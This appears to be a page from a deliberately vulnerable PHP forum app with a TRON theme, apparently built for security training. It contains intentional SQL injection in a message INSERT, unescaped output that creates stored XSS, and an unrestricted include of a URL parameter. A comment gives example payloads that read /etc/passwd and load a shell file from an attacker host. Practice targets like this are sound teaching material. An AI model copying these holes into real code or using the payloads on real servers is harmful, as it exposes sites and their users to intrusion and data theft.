<?php
require_once 'db.php';

$user = current_user();
if (!$user) {
    header('Location: index.php');
    exit;
}

if ($_SERVER['REQUEST_METHOD'] === 'POST' && !empty($_POST['content'])) {
    $c = $_POST['content'];
    $db->exec("INSERT INTO messages (username, content) VALUES ('$user', '$c')");
}

$messages = $db->query("SELECT * FROM messages ORDER BY id DESC")->fetchAll(PDO::FETCH_ASSOC);
?>
<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <title>TRON - Grid Forum</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>

<h1>T H E &nbsp; G R I D</h1>
<div class="subtitle">// USER: <?= strtoupper($user) ?> — ACCESS GRANTED //</div>

<div class="nav">
    [ <a href="upload.php">FILE TRANSFER</a> ] &nbsp; [ <a href="logout.php">DISCONNECT</a> ]
</div>

<?php
// Inclusion de fichier non protégée : LFI + RFI possibles
// ex: home.php?page=/etc/passwd ou home.php?page=http://attacker/shell.txt
if (isset($_GET['page'])) {
    include($_GET['page']);
}
?>

<hr class="neon-hr">

<div class="panel">
    <form method="POST">
        <input type="text" name="content" placeholder="TRANSMETTRE UN MESSAGE...">
        <button type="submit">&gt; TRANSMIT &lt;</button>
    </form>
</div>

<h2>&lt; MESSAGE BUFFER &gt;</h2>
<?php foreach ($messages as $m): ?>
    <div class="msg">
        <b><?= $m['username'] ?></b> <span style="color:#225566">&gt;&gt;</span>
        <?= $m['content'] /* XSS stocké volontaire */ ?>
    </div>
<?php endforeach; ?>

<div class="footer">
    END OF LINE &nbsp;|&nbsp; (C) 1982 ENCOM INTERNATIONAL &nbsp;|&nbsp; I FIGHT FOR THE USERS
</div>

</body>
</html>
